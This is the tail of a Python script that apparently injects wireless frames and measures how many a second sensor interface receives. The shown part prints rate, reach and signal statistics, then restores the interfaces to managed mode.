                          f" | transmit only", flush=True)
                else:
                    reach = 100.0 * (monitor.heard - baseline) / sent if sent else 0.0
                    print(
                        f"[{elapsed:7.1f}s] sent {sent:7d} ({sent / elapsed:5.0f} fps)"
                        f" | heard {monitor.heard:7d} ({reach:5.1f}%)"
                        f" | {monitor.length_note():<12} {length_verdict(monitor.lengths)}"
                        f" | rssi {rssi} | {verdict(avg, holes)}",
                        flush=True,
                    )
    finally:
        stopped["flag"] = True
        signal.signal(signal.SIGINT, signal.SIG_IGN)
        sock.close()
        monitor.stop()
        monitor.join(timeout=5)
        elapsed = time.time() - started
        print()
        print(f"stopped after {elapsed:.1f}s, {sent} frames sent")
        if sent and not args.solo:
            heard = monitor.heard - baseline
            print(f"average {sent / elapsed:.0f} fps, heard {heard} ({100.0 * heard / sent:.1f}%)")
        elif sent:
            print(f"average {sent / elapsed:.0f} fps, transmit only")
        if monitor.lengths:
            top = monitor.lengths.most_common(4)
            print("lengths at the sensor: "
                  + ", ".join(f"{length} B x{count}" for length, count in top))
        drop_sensor(sensor, converted)
        restore(inject)
        print(f"{inject} back in managed mode")
        if sense is not None:
            link = run(["iw", "dev", sense, "link"], check=False).stdout
            first = link.splitlines()[0] if link.strip() else "not connected"
            print(f"{sense}: {first}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
